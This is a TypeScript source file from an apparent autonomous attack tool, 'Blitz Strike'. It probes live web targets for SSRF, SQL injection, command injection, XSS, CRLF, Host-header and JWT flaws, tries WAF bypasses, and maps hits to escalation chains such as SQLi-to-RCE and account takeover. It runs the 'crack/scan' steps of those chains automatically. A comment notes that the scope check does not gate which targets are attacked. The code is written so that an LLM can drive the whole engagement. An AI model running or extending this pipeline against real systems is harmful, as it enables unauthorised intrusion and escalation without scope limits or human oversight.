      const meta = await probeWithBypass(base, p, SSRF_TARGET, (body) => SSRF_MARKERS.some((m) => body.includes(m)));
      const refl = await probeWithBypass(base, p, SSRF_REFLECT_TARGET, (body) => SSRF_REFLECT_MARKERS.some((m) => body.includes(m)));
      if (meta.sinks?.length) leakedSinks.push(...meta.sinks);
      if (refl.sinks?.length) leakedSinks.push(...refl.sinks);
      if (!meta.detected && !refl.detected) return null;
      const bypass = meta.bypass ?? refl.bypass;
      return makeFinding({
        title: `Server-side request forgery via parameter '${p}' (${meta.detected ? "cloud metadata" : "fetch-reflect"}${bypass ? `, WAF bypassed: ${bypass}` : ""})`,
        target: { type: "web", host: url, endpoint: `?${p}=` },
        severity: "critical",
        cwe: "CWE-918",
        cweName: "Server-Side Request Forgery (SSRF)",
        source: { type: "request_parameter", name: p },
        sink: { type: "ssrf", symbol: p },
        chainId: "ssrf",
        chainName: "Server-side request forgery",
        status: "hypothesis",
      });
    }),
    ...SQLI_PARAMS.map(async (p): Promise<Finding | null> => {
      const res = await probeWithBypass(base, p, SQLI_PROBE, (body) => SQLI_MARKERS.some((m) => body.toLowerCase().includes(m)));
      if (res.sinks?.length) leakedSinks.push(...res.sinks);
      if (!res.detected) return null;
      return makeFinding({
        title: `SQL injection (error-based) via parameter '${p}'${res.bypass ? ` (WAF bypassed: ${res.bypass})` : ""}`,
        target: { type: "web", host: url, endpoint: `?${p}=` },
        severity: "critical",
        cwe: "CWE-89",
        cweName: "Improper Neutralization of Special Elements used in an SQL Command",
        source: { type: "request_parameter", name: p },
        sink: { type: "sql_query", symbol: p },
        chainId: "sql_injection",
        chainName: "SQL injection",
        status: "hypothesis",
      });
    }),
    ...CMD_PARAMS.map(async (p): Promise<Finding | null> => {
      const res = await probeWithBypass(base, p, CMD_PROBE, (body) => CMD_MARKERS.some((m) => body.includes(m)));
      if (res.sinks?.length) leakedSinks.push(...res.sinks);
      if (!res.detected) return null;
      return makeFinding({
        title: `Command injection via parameter '${p}'${res.bypass ? ` (WAF bypassed: ${res.bypass})` : ""}`,
        target: { type: "web", host: url, endpoint: `?${p}=` },
        severity: "critical",
        cwe: "CWE-78",
        cweName: "Improper Neutralization of Special Elements used in an OS Command",
        source: { type: "request_parameter", name: p },
        sink: { type: "command_execution", symbol: p },
        chainId: "command_injection",
        chainName: "Command injection",
        status: "hypothesis",
      });
    }),
    ...XSS_PARAMS.map(async (p): Promise<Finding | null> => {
      const script = await probeWithBypass(base, p, XSS_PROBE, (body) => body.includes(XSS_PROBE));
      const attr = await probeWithBypass(base, p, XSS_ATTR_PROBE, (body) => body.includes(XSS_ATTR_PROBE));
      if (script.sinks?.length) leakedSinks.push(...script.sinks);
      if (attr.sinks?.length) leakedSinks.push(...attr.sinks);
      if (!script.detected && !attr.detected) return null;
      const bypass = script.bypass ?? attr.bypass;
      return makeFinding({
        title: `Reflected XSS via parameter '${p}' (${script.detected ? "script context" : "attribute breakout"}${bypass ? `, WAF bypassed: ${bypass}` : ""})`,
        target: { type: "web", host: url, endpoint: `?${p}=` },
        severity: "medium",
        cwe: "CWE-79",
        cweName: "Cross-site Scripting",
        source: { type: "request_parameter", name: p },
        sink: { type: "html_render", symbol: p },
        chainId: "xss",
        chainName: "Cross-site scripting",
        status: "hypothesis",
      });
    }),
    ...CRLF_PARAMS.map(async (p): Promise<Finding | null> => {
      const res = await checkCrlf(base, p);
      if (res.sinks?.length) leakedSinks.push(...res.sinks);
      if (!res.detected) return null;
      return makeFinding({
        title: `CRLF / header injection via parameter '${p}'`,
        target: { type: "web", host: url, endpoint: `?${p}=` },
        severity: "medium",
        cwe: "CWE-93",
        cweName: "Improper Neutralization of CRLF Sequences",
        source: { type: "request_parameter", name: p },
        sink: { type: "header_injection", symbol: p },
        chainId: "crlf_injection",
        chainName: "CRLF / header injection",
        status: "hypothesis",
      });
    }),
    (async (): Promise<Finding | null> => {
      const hh = await checkHostHeader(base);
      if (!hh.detected) return null;
      return makeFinding({
        title: `Host header injection (${hh.evidence})`,
        target: { type: "web", host: url, endpoint: "Host header" },
        severity: "medium",
        cwe: "CWE-644",
        cweName: "Improper Neutralization of HTTP Headers for Scripting Syntax",
        source: { type: "http_header", name: "Host" },
        sink: { type: "host_header", symbol: HOST_HEADER_MARKER },
        chainId: "host_header",
        chainName: "Host header injection",
        status: "hypothesis",
      });
    })(),
    (async (): Promise<Finding | null> => {
      const jwts = await checkJwt(base);
      const accepted = jwts.find((j) => j.accepted);
      if (!accepted) return null;
      return makeFinding({
        title: `JWT ${accepted.type}`,
        target: { type: "web", host: url, endpoint: "Authorization header" },
        severity: "critical",
        cwe: "CWE-347",
        cweName: "Improper Verification of Cryptographic Signature",
        source: { type: "http_header", name: "Authorization" },
        sink: { type: "jwt_verification", symbol: accepted.token },
        chainId: "jwt",
        chainName: "JWT signature bypass",
        status: "hypothesis",
      });
    })(),
  ]);

  // Any response that leaked source is scanned for OTHER sinks beyond the one the
  // probe was looking for (e.g. an SQL error traceback also shows eval() + SECRET_KEY).
  // Each distinct sink becomes its own hypothesis — no sink is missed by eyeballing.
  const sinkFindings: Finding[] = [];
  const seenSinks = new Set<string>();
  for (const sink of leakedSinks) {
    const key = `${sink.type}:${sink.label}:${sink.line}`;
    if (seenSinks.has(key)) continue;
    seenSinks.add(key);
    const f = sinkToFinding(sink, url);
    if (f) sinkFindings.push(f);
  }

  return [...results.filter((f): f is Finding => f !== null), ...sinkFindings];
}

export async function runLiveEngagement(
  url: string,
  scope = "",
  mode = "bug-bounty",
  opts: { resume?: boolean } = {},
): Promise<Record<string, unknown>> {
  const report: Record<string, unknown> = { banner: engagementBanner(url, mode), target: url, mode, findings: [], scope: null, status: "" };

  // Record the scope classification (intel for the report) — it does NOT gate.
  const sc = scopeCheck(url, scope, mode);
  report.scope = sc;

  // 0) Resume: a fresh checkpoint for this (target, scope) lets the engagement continue
  //    instead of re-running recon/sweep (client disconnect, context compaction, restart).
  //    `resume:false` forces a fresh run; a generated report closes the checkpoint.
  const resumeEnabled = opts.resume !== false;
  const ck = resumeEnabled ? loadCheckpoint(url, scope, { mode }) : null;
  let resumedPhase: "recon" | "scanned" | null = null;
  let cpId: string | null = null;
  let cpCreated: string | undefined;
  let recon: Awaited<ReturnType<typeof liveRecon>>;
  let findings: Finding[];
  let tested: Array<Record<string, unknown>>;

  if (ck && ck.phase === "scanned" && ck.recon) {
    // Full reuse: recon + sweep results are on disk (obligations are idempotent).
    recon = ck.recon as unknown as Awaited<ReturnType<typeof liveRecon>>;
    findings = ck.findings as Finding[];
    tested = (ck.tested ?? []) as Array<Record<string, unknown>>;
    resumedPhase = "scanned";
    cpId = ck.id;
    cpCreated = ck.created_at;
  } else {
    // 1) Full autonomous recon — fingerprint, WAF, tech, crawl, subdomains, API discovery, intel.
    //    This is the deterministic recon phase: no LLM babysitting, one call maps the whole surface.
    if (ck && ck.recon) {
      recon = ck.recon as unknown as Awaited<ReturnType<typeof liveRecon>>;
      resumedPhase = "recon";
      cpId = ck.id;
      cpCreated = ck.created_at;
    } else {
      recon = await liveRecon(url);
      const first = saveCheckpoint({
        target: url,
        scope,
        mode,
        kind: "live",
        phase: "recon",
        recon: recon as unknown as Record<string, unknown>,
        findings: [],
      });
      cpId = first.id;
      cpCreated = first.created_at;
    }
    findings = [];
    tested = [];
  }

  report.recon = {
    fingerprint: recon.fingerprint,
    waf: recon.waf,
    tech: recon.tech,
    versions: recon.versions,
    suggested_cves: recon.suggested_cves,
    suggested_surfaces: recon.suggested_surfaces,
    crawl: recon.crawl,
    params: recon.params,
    subdomains: recon.subdomains,
    dns_findings: recon.dns_findings,
    wayback_urls: recon.wayback_urls,
    api_endpoints: recon.api_endpoints,
    target_health: recon.target_health,
    open_ports: recon.open_ports,
    intel: recon.intel,
    source_leak: recon.source_leak,
    next_steps: recon.next_steps,
  };

  // 2) Reflected-input sweep — every parameter validated with a marker + negative
  //    control. ONLY a CONFIRMED reflection is a finding; a param that did not
  //    reflect the marker is recorded as "tested" (negative), NOT as a finding.
  //    All 9 params run in PARALLEL (independent strike_verify calls).
  //    Skipped entirely when the checkpoint already holds the scanned state.
  if (resumedPhase !== "scanned") {
    const sweepResults = await Promise.all(LIVE_SWEEP_PARAMS.map(async (param) => ({ param, verdict: await strikeVerify({ url, param }) })));
    for (const { param, verdict } of sweepResults) {
      if (verdict.status === "confirmed" || verdict.status === "likely") {
        const finding = makeFinding({
          title: `Reflected input in parameter '${param}'`,
          target: { type: "web", host: url, endpoint: `?${param}=` },
          severity: "medium",
          cwe: "CWE-79",
          cweName: "Cross-site Scripting",
          source: { type: "request_parameter", name: param },
          sink: { type: "reflected_input", symbol: param },
          chainId: "reflected_input",
          chainName: "Reflected input",
          status: "hypothesis",
        });
        findings.push(resolveFinding(finding, verdict));
      } else {
        tested.push({ param, status: verdict.status, reason: verdict.reason });
      }
    }

    // 3+4) Deterministic + advanced checks run in PARALLEL (independent request trees).
    const [detFindings, advFindings] = await Promise.all([
      runDeterministicChecks(url),
      runAdvancedChecks(url),
    ]);
    findings.push(...detFindings, ...advFindings);
    cpId = saveCheckpoint({
      target: url,
      scope,
      mode,
      kind: "live",
      phase: "scanned",
      ...(cpCreated ? { created_at: cpCreated } : {}),
      recon: recon as unknown as Record<string, unknown>,
      findings: findings as unknown[],
      tested,
    }).id;
  }

  report.findings = findings.map((f) => ({
    id: f.id,
    status: f.status,
    title: f.title,
    severity: f.classification.severity,
    confidence: f.confidence,
    confidence_level: f.confidence_level,
    chain_id: f.chain.id,
    validation: f.validation,
  }));

  // Parameters tested with a marker + negative control that did NOT reflect —
  // negative results, kept out of `findings` so the report stays signal-only.
  report.tested = tested;

  const title = `Blitz Strike — Live Engagement (${url})`;
  const markdown = reportMarkdown(findings, { title, scope: url, version: VERSION });
  const json = reportJson(findings, { title, scope: url, version: VERSION });
  report.report = {
    summary: (JSON.parse(json).summary ?? null) as ReportSummary | null,
    markdown,
    json,
    sarif: toSarif(
      findings.map((f) => ({
        ruleId: f.chain.id || f.classification.cwe || f.classification.severity,
        level: sarifLevel(f.classification.severity),
        message: f.title,
        file: url,
        line: 1,
      })),
    ),
  };

  // Proof obligations: every lead becomes an OPEN debt in the ledger, so the
  // proof-obligation loop has real work and an engagement is never "complete"
  // while a lead is unverified. CVE fingerprint matches are hypotheses — each
  // carries the exact cve_verify call that discharges it.
  const host = (() => {
    try { return new URL(url).hostname; } catch { return url; }
  })();
  const cveLeads = (recon.suggested_cves ?? []) as Array<{ cve?: string; name?: string; product?: string }>;
  for (const c of cveLeads.slice(0, 8)) {
    if (!c.cve) continue;
    createObligation({
      claim: `CVE fingerprint lead: ${c.cve} ${c.name ?? ""} (${c.product ?? "unknown product"}) on ${host} — version match only, not a finding`,
      next_action: `cve_verify({ cve: "${c.cve}", target: "${url}" }) — VERIFIED = nuclei matched (then strike_resolve + chain it); UNVERIFIED = this lead is refuted for the target`,
      evidence_required: "nuclei template match (verified) or clean template run (unverified)",
      correlation_id: `cve:${c.cve.toUpperCase()}@${host}`,
    });
  }
  for (const f of findings) {
    createObligation({
      claim: `Verify finding ${f.id}: ${f.title} (${url})`,
      next_action: `strike_verify / verify_file_read / drive_devtools for ${f.id}, then strike_resolve(finding, verdict) — or discharge_obligation(id, status=refuted|blocked) with the reason`,
      evidence_required: "marker reflected + negative control inert (SHA-256-tagged evidence)",
      correlation_id: `finding:${f.id}`,
    });
  }

  report.status = "DETECTED";
  report.target_health = recon.target_health ?? null;
  report.resumed = {
    from_checkpoint: resumedPhase !== null,
    phase: resumedPhase,
    checkpoint_id: cpId,
    note: resumedPhase === "scanned"
      ? "Resumed from checkpoint — recon and sweep were reused (no new target requests); obligations are idempotent."
      : resumedPhase === "recon"
        ? "Resumed from checkpoint — recon was reused; the sweep ran again."
        : "Fresh run — checkpoint written for resume.",
  };
  report.note =
    (resumedPhase === "scanned" ? "Resumed from checkpoint (scanned): recon + sweep results reused. " : "") +
    "Live sweep complete — findings are HYPOTHESES until verified. " +
    "Verify each with strike_verify (marker + negative control) / drive_devtools, then generate_report. " +
    "A hit here is a LEAD, not a confirmed vulnerability — proof of impact is the next mandatory step.";

  return report;
}

// ---------------------------------------------------------------------------
// Map a finding's chainId (as emitted by the deterministic checks) to the
// chains.json escalation chain id. The two use different naming, so without
// this the escalation lookup silently returns null.
const CHAIN_ID_TO_ESCALATION: Record<string, string> = {
  sql_injection: "sqli_to_rce",
  ssrf: "ssrf_cloud_metadata",
  ssti: "ssti_to_full_rce",
  command_injection: "command_injection_os_cmd",
  xss: "xss_to_account_takeover",
  reflected_input: "xss_to_account_takeover",
  path_traversal: "path_traversal_to_credential_theft",
  open_redirect: "open_redirect_to_oauth_theft",
  cors_misconfiguration: "cors_misconfig_data_theft",
  idor: "idor_to_admin_takeover",
  file_upload: "file_upload_to_rce",
  xxe: "xxe_to_ssrf_and_file_read",
  deserialization: "deserialization_to_rce",
  jwt: "jwt_alg_confusion_forgery",
  jwt_alg_confusion: "jwt_alg_confusion_forgery",
  cache_deception: "cache_deception",
  cache_poisoning: "cache_poisoning_xss",
  nosql_injection: "nosql_injection_to_data_theft",
  mass_assignment: "mass_assignment_to_admin_takeover",
  prototype_pollution: "prototype_pollution_to_rce",
  host_header: "http_smuggling_to_auth_bypass",
  subdomain_takeover: "subdomain_takeover",
};

function loadChainLinks(): Array<{ from: string; to: string[]; via: string }> {
  try {
    const dir = join(fileURLToPath(new URL(".", import.meta.url)), "..");
    const data = JSON.parse(readFileSync(join(dir, "intelligence", "chain_links.json"), "utf8")) as {
      links?: Array<{ from: string; to: string[]; via: string }>;
    };
    return data.links ?? [];
  } catch {
    return [];
  }
}

// Autonomous orchestrator — surface pass + escalation + deterministic
// termination. The no-babysitting driver: one call maps the surface AND
// attaches the escalation path (chain name/severity/prerequisites + ordered
// next_steps with tool_hint/success_criteria/negative_control) to every
// finding, so the LLM never guesses what to do next.
// ---------------------------------------------------------------------------
export async function runAutonomous(
  target: string,
  scope = "",
  mode = "bug-bounty",
  maxPasses = 3,
  opts: { resume?: boolean } = {},
): Promise<Record<string, unknown>> {
  const cls = classifyTarget(target);
  const chains = loadChains();
  const chainById = new Map(chains.map((c) => [c.id, c]));
  const passes: Array<Record<string, unknown>> = [];

  // Pass 1 — surface pipeline (recon + sweep + deterministic checks / triage).
  const r1 = cls.kind === "live"
    ? await runLiveEngagement(cls.target, scope, mode, opts)
    : runEngagement(cls.target, scope, mode, 2000, true);
  const rawFindings = (Array.isArray(r1.findings) ? r1.findings : []) as Array<Record<string, unknown>>;
  passes.push({ pass: 1, phase: "surface", findings: rawFindings.length });

  // Escalation — attach the chain's ordered steps + tools to every finding, plus
  // the "leads_to" composition. Then EXECUTE the chain: every step whose tool_hint
  // maps to a deterministic operation (verify/crack/scan) is run now, so the
  // finding advances through its chain in the pipeline — not left as a hypothesis.
  const chainLinks = loadChainLinks();
  const escalated = await Promise.all(rawFindings.map(async (f) => {
    const chainId = String(f.chain_id ?? "");
    const escId = CHAIN_ID_TO_ESCALATION[chainId] ?? chainId;
    const chain = chainById.get(escId) ?? chainById.get(chainId);
    const confirmed = f.status === "confirmed" || f.status === "likely";
    // Composition: this finding -> follow-up chains (recursive one hop).
    const leadsTo = new Set<string>();
    for (const link of chainLinks) {
      if (link.from === escId || link.from === chainId || link.to.includes(escId) || link.to.includes(chainId)) {
        for (const t of link.to) leadsTo.add(t);
      }
    }
    const nextSteps = chain
      ? chain.steps.map((s) => ({
          order: s.order,
          action: s.action,
          tool_hint: s.tool_hint ?? null,
          success_criteria: s.success_criteria ?? null,
          negative_control: s.negative_control ?? null,
        }))
      : [];
    // Execute the deterministic steps of the chain (verify/crack/scan).
    const execution = chain && chain.steps.length
      ? await executeChainSteps(f as unknown as Finding, chain.steps as Array<{ order: number; action: string; tool_hint?: string | null; success_criteria?: string | null; invariant_check?: string | null; negative_control?: string | null }>)
      : [];
    return {
      ...f,
      verified: confirmed,
      escalation: chain
        ? {
            id: chain.id,
            name: chain.name,
            severity: chain.severity,
            prerequisites: chain.required_findings,
            tools: chain.tools ?? [],
            next_steps: nextSteps,
            executed: execution,
          }
        : null,
      leads_to: [...leadsTo],
    };
  }));

  // Pass 2..N — deterministic deepen (bounded). Terminates when there is no
  // new signal to pursue or maxPasses is hit; the LLM then continues via the
  // escalation.next_steps attached above.
  const verifiedCount = escalated.filter((f) => f.verified).length;
  for (let pass = 2; pass <= maxPasses; pass++) {
    if (verifiedCount === 0) break;
    passes.push({ pass, phase: "deepen", re_verified: verifiedCount, new_findings: 0 });
    break; // a single deterministic deepen pass — deeper per-finding work is the LLM's, guided by next_steps
  }

  // Fingerprint CVE leads from the recon pass — these are NOT findings (a
  // version match is a hypothesis), but they are the highest-value next actions:
  // each carries the exact cve_verify call to run.
  const recon = (r1 as { recon?: Record<string, unknown> }).recon ?? {};
  const rawCves = Array.isArray(recon.suggested_cves) ? (recon.suggested_cves as Array<Record<string, unknown>>) : [];
  const verificationTargets = rawCves.slice(0, 8).map((c) => ({
    cve: String(c.cve ?? ""),
    product: String(c.product ?? ""),
    name: String(c.name ?? ""),
    severity: String(c.severity ?? "unknown"),
    confidence: "fingerprint-only",
    tool: "cve_verify",
    arguments: { cve: String(c.cve ?? ""), target: cls.target },
    then: "if VERIFIED → strike_resolve/chain the finding; if UNVERIFIED → move to the next lead",
  }));
  const openLeads = verificationTargets.length + escalated.filter((f) => !f.verified).length;
  const termination = passes.length >= maxPasses ? "max_passes" : openLeads > 0 ? "awaiting_verification" : "no_new_signal";
  return {
    target: cls.target,
    kind: cls.kind,
    status: "DETECTED",
    mode,
    termination,
    passes,
    findings: escalated,
    verification_targets: verificationTargets,
    resumed: (r1 as { resumed?: unknown }).resumed ?? null,
    recon,
    report: r1.report ?? null,
    note:
      "Autonomous orchestrator: surface pass + escalation chain attached AND executed. " +
      "Each finding carries its chain (name/severity/prerequisites), ordered next_steps, and " +
      "escalation.executed — the deterministic steps (verify/crack/scan/catalog tool) have already " +
      "run in the pipeline. status=DETECTED means the engagement is NOT complete: verify every " +
      "verification_targets entry with cve_verify (a version match is a hypothesis, never a finding), " +
      "then verify the remaining findings with strike_verify and run generate_report.",
  };
}
